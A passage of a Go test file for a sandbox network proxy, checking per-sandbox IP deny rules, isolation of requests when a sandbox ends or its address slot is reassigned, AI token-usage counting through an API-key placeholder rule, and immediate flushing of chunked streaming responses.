	denied, open8 := netip.MustParseAddr("93.184.216.34"), netip.MustParseAddr("8.8.8.8")
	// s2 is held (a policy) with no rules: dialled unchecked. s1 has rules.
	if _, _, err := m.ApplyPolicy("s2", netip.MustParseAddr("10.200.0.9"), Policy{SandboxID: "s2", AIEnabled: true}); err != nil {
		t.Fatal(err)
	}
	m.SetIPRules("s1", rules)
	if c := m.ipCheckFor("s1", &compiledPolicy{mode: ModeAllowlist}); c == nil || c.rules != rules || !c.named {
		t.Fatalf("s1's check: %+v", c)
	}
	if m.ipCheckFor("s2", nil) != nil {
		t.Fatal("s2 has no rules")
	}
	if m.AdmitsDial("s1", denied) || !m.AdmitsDial("s1", open8) || !m.AdmitsDial("s2", denied) {
		t.Fatal("AdmitsDial does not keep to each sandbox's rules")
	}
	// A sandbox the proxy no longer holds gets none of its dials, its rules gone with it, and neither does one it never
	// held; a held one keeps its dials.
	m.RemoveSandbox("s1")
	m.RemoveSandbox("s2")
	for _, id := range []string{"s1", "s2", "s3"} {
		if m.AdmitsDial(id, open8) {
			t.Fatalf("%s, not held, was dialled", id)
		}
	}
	m.ipMu.RLock()
	left := len(m.ipByID)
	m.ipMu.RUnlock()
	if left != 0 {
		t.Fatalf("RemoveSandbox kept %d sandboxes' rules", left)
	}
}

// A request held open across its sandbox's end (its body one byte short while the sandbox is removed, the policy read
// at its arrival) never dials a block the sandbox's rules deny: the proxy drops the sandbox before its rules, and a
// dial for a sandbox it no longer holds is refused.
func TestARequestHeldAcrossItsSandboxsEndIsNotDialled(t *testing.T) {
	up := newTestUpstreamBundle(t)
	var hits atomic.Int32
	up.addHTTP(t, "denied.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	up.addHTTP(t, "ok.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	mgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS(), BodyPeekTimeout: 5 * time.Second})
	_, httpAddr := startTestListeners(t, mgr)
	if _, _, err := mgr.ApplyPolicy("sbx-end", netip.MustParseAddr("127.0.0.1"), Policy{SandboxID: "sbx-end", AIEnabled: true}); err != nil {
		t.Fatal(err)
	}
	deniedIP := up.hostIPs["denied.test"]
	mgr.SetIPRules("sbx-end", &IPRules{Deny: []netip.Prefix{netip.PrefixFrom(deniedIP, 32)}})
	send := func(host, body string) net.Conn {
		t.Helper()
		c, err := net.Dial("tcp", httpAddr)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = c.Close() })
		_, _ = io.WriteString(c, "POST /x HTTP/1.1\r\nHost: "+host+"\r\nContent-Length: 2\r\n\r\n"+body)
		return c
	}
	status := func(c net.Conn) int {
		t.Helper()
		_ = c.SetReadDeadline(time.Now().Add(10 * time.Second))
		resp, err := http.ReadResponse(bufio.NewReader(c), nil)
		if err != nil {
			t.Fatalf("read: %v", err)
		}
		_ = resp.Body.Close()
		return resp.StatusCode
	}
	// Open mode reaches an undenied host, never the denied one.
	if code := status(send("ok.test", "ab")); code != http.StatusOK {
		t.Fatalf("an undenied host: %d", code)
	}
	if code := status(send("denied.test", "ab")); code == http.StatusOK || hits.Load() != 0 {
		t.Fatalf("the denied host was dialled: %d (%d hits)", code, hits.Load())
	}
	// The held request: its policy read, its body one byte short while the sandbox ends. A request holds st.sem from
	// just after its policy is read, through the body peek, to its answer.
	st, _, _ := mgr.lookupByID("sbx-end")
	waitForCondition(t, 2*time.Second, "the earlier requests to end", func() bool { return len(st.sem) == 0 })
	held := send("denied.test", "a")
	waitForCondition(t, 2*time.Second, "the held request to be peeking", func() bool { return len(st.sem) > 0 })
	mgr.RemoveSandbox("sbx-end")
	_, _ = io.WriteString(held, "b")
	if code := status(held); code == http.StatusOK || hits.Load() != 0 {
		t.Fatalf("a request held across its sandbox's end dialled the denied host: %d (%d hits)", code, hits.Load())
	}
}

// A plain-HTTP connection serves only the sandbox it was accepted for (issue 1288): a request pipelined behind a slow
// one while the slot passes to a new sandbox with a wider policy is refused, never served under the new one's policy.
func TestAPipelinedRequestIsNotServedUnderTheSlotsNextSandbox(t *testing.T) {
	up := newTestUpstreamBundle(t)
	gate, arrived := make(chan struct{}), make(chan struct{}, 1)
	up.addHTTP(t, "slow.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		arrived <- struct{}{}
		<-gate
		w.WriteHeader(http.StatusOK)
	}))
	var hits atomic.Int32
	up.addHTTP(t, "target.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	mgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS()})
	_, httpAddr := startTestListeners(t, mgr)
	slot := netip.MustParseAddr("127.0.0.1")
	// Sandbox X may reach slow.test only.
	if _, _, err := mgr.ApplyPolicy("sbx-x", slot, Policy{SandboxID: "sbx-x", AIEnabled: true, Mode: ModeAllowlist, AllowHosts: []string{"slow.test"}}); err != nil {
		t.Fatal(err)
	}
	c, err := net.Dial("tcp", httpAddr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_, _ = io.WriteString(c, "GET /1 HTTP/1.1\r\nHost: slow.test\r\n\r\nGET /2 HTTP/1.1\r\nHost: target.test\r\n\r\n")
	select {
	case <-arrived:
	case <-time.After(5 * time.Second):
		t.Fatal("the first request never reached its upstream")
	}
	// X ends; sandbox A, open to everything, takes the slot while the first request is held.
	mgr.RemoveSandbox("sbx-x")
	if _, _, err := mgr.ApplyPolicy("sbx-a", slot, Policy{SandboxID: "sbx-a", AIEnabled: true}); err != nil {
		t.Fatal(err)
	}
	close(gate)
	_ = c.SetReadDeadline(time.Now().Add(10 * time.Second))
	br := bufio.NewReader(c)
	for i := 1; i <= 2; i++ {
		resp, err := http.ReadResponse(br, nil)
		if err != nil {
			t.Fatalf("response %d: %v", i, err)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		_ = resp.Body.Close()
		if i == 2 && resp.StatusCode != http.StatusForbidden {
			t.Fatalf("the pipelined request was answered %d", resp.StatusCode)
		}
	}
	if n := hits.Load(); n != 0 {
		t.Fatalf("the pipelined request reached target.test under the slot's next sandbox (%d hits)", n)
	}
	// A connection A opens itself is A's.
	c2, err := net.Dial("tcp", httpAddr)
	if err != nil {
		t.Fatal(err)
	}
	defer c2.Close()
	_, _ = io.WriteString(c2, "GET /3 HTTP/1.1\r\nHost: target.test\r\n\r\n")
	_ = c2.SetReadDeadline(time.Now().Add(10 * time.Second))
	resp, err := http.ReadResponse(bufio.NewReader(c2), nil)
	if err != nil || resp.StatusCode != http.StatusOK || hits.Load() != 1 {
		t.Fatalf("A's own connection: %v %v (%d hits)", resp, err, hits.Load())
	}
	_ = resp.Body.Close()
}

// Issue 379: a sandbox's AI usage is counted only while it has a proxy policy. Before one is applied the proxy tracks
// nothing for it; with a secret rule for an AI provider, a request through it counts its tokens.
func TestAIUsageIsCountedOnlyWhileTheSandboxHasAProxyPolicy(t *testing.T) {
	const real, ph = "sk-openai-REAL-KEY-379", "blink_ai_openai_ph_379"
	up := newTestUpstreamBundle(t)
	up.addHTTPS(t, "api.openai.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer "+real {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"id":"chat-1","model":"gpt-4o","usage":{"prompt_tokens":12,"completion_tokens":3,"total_tokens":15}}`))
	}))
	mgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS()})
	httpsAddr, _ := startTestListeners(t, mgr)
	if _, ok := mgr.AIUsage("sbx-379"); ok {
		t.Fatal("the proxy tracks a sandbox it has no policy for")
	}
	caPEM, _, err := mgr.ApplyPolicy("sbx-379", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-379",
		AIEnabled: true,
		Rules: []Rule{{Name: "openai", Kind: KindAIProvider, Provider: "openai", Placeholder: ph, Value: real,
			Hosts: []string{"api.openai.test"}}},
	})
	if err != nil {
		t.Fatal(err)
	}
	req, _ := http.NewRequest("POST", "https://api.openai.test/v1/chat/completions", strings.NewReader(`{}`))
	req.Header.Set("Authorization", "Bearer "+ph)
	resp, err := guestHTTPSClient(t, httpsAddr, caPEM).Do(req)
	if err != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("an AI request through the secret rule: %v %v", err, resp)
	}
	_, _ = io.ReadAll(resp.Body)
	resp.Body.Close()
	u, ok := mgr.AIUsage("sbx-379")
	if !ok || !u.AIEnabled || u.Requests != 1 || u.TotalTokens != 15 || u.ByProvider["openai"].Requests != 1 {
		t.Fatalf("usage = %+v (tracked %v); want the request and its 15 tokens counted", u, ok)
	}
}

// Chunked responses (Content-Length unknown) must flush each chunk to the guest immediately on both
// MITM HTTPS and plain HTTP proxy paths instead of sitting in net/http's 4 KiB bufio.Writer until
// 4 KiB accumulates or the upstream closes.
func TestChunkedStreamsFlushEachChunkImmediately(t *testing.T) {
	up := newTestUpstreamBundle(t)
	var gateMu sync.Mutex
	var releaseSecond chan struct{}
	nextGate := func() chan struct{} {
		ch := make(chan struct{})
		gateMu.Lock()
		releaseSecond = ch
		gateMu.Unlock()
		return ch
	}
	streamHandler := func(contentType string) http.HandlerFunc {
		return func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", contentType)
			w.WriteHeader(http.StatusOK)
			fl, _ := w.(http.Flusher)
			_, _ = w.Write([]byte("{\"chunk\":1}\n"))
			if fl != nil {
				fl.Flush()
			}
			gateMu.Lock()
			gate := releaseSecond
			gateMu.Unlock()
			select {
			case <-gate:
			case <-r.Context().Done():
				return
			}
			_, _ = w.Write([]byte("{\"chunk\":2}\n"))
			if fl != nil {
				fl.Flush()
			}
		}
	}
	up.addHTTPS(t, "stream.https.test", streamHandler("application/x-ndjson"))
	up.addHTTP(t, "stream.http.test", streamHandler("text/event-stream"))
	up.addHTTP(t, "ndjson.http.test", streamHandler("application/x-ndjson"))

	mgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS()})
	httpsAddr, httpAddr := startTestListeners(t, mgr)
	caPEM, _, err := mgr.ApplyPolicy("sbx-stream", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-stream",
		AIEnabled: true,
	})
	if err != nil {
		t.Fatal(err)
	}

	httpsClient := guestHTTPSClient(t, httpsAddr, caPEM)
	httpClient := &http.Client{
		Transport: &http.Transport{
			DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(ctx, network, httpAddr)
			},
		},
	}

	cases := []struct {
		name   string
		client *http.Client
		url    string
	}{
		{"https_ndjson", httpsClient, "https://stream.https.test/stream"},
		{"http_sse", httpClient, "http://stream.http.test/stream"},
		{"http_ndjson", httpClient, "http://ndjson.http.test/stream"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			gate := nextGate()
			ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
			defer cancel()
			req, err := http.NewRequestWithContext(ctx, http.MethodGet, tc.url, nil)
			if err != nil {
				t.Fatal(err)
			}
			resp, err := tc.client.Do(req)
			if err != nil {
				close(gate)
				t.Fatalf("request failed: %v", err)
			}
			defer resp.Body.Close()

			br := bufio.NewReader(resp.Body)
			line1, err := br.ReadString('\n')
			if err != nil || strings.TrimSpace(line1) != `{"chunk":1}` {
				close(gate)
				t.Fatalf("chunk1=%q err=%v (chunk was buffered until upstream sent chunk2/EOF)", line1, err)
			}
			// Only release chunk 2 after chunk 1 arrived at the guest client.
			close(gate)
			line2, err := br.ReadString('\n')
			if err != nil || strings.TrimSpace(line2) != `{"chunk":2}` {
				t.Fatalf("chunk2=%q err=%v", line2, err)
			}
		})
	}
}

func TestShouldFlushEach(t *testing.T) {
	if shouldFlushEach(&http.Response{ContentLength: 128, Header: http.Header{"Content-Type": {"application/json"}}}) {
		t.Fatal("fixed-length JSON should not flush each read")
	}
	if !shouldFlushEach(&http.Response{ContentLength: -1, Header: http.Header{"Content-Type": {"application/octet-stream"}}}) {
		t.Fatal("chunked (ContentLength == -1) response must flush each read")
	}
	for _, ct := range []string{"text/event-stream; charset=utf-8", "application/x-ndjson", "application/ndjson", "application/jsonl"} {
		if !shouldFlushEach(&http.Response{ContentLength: 64, Header: http.Header{"Content-Type": {ct}}}) {
			t.Fatalf("streaming content-type %q must flush each read", ct)
		}
	}
}
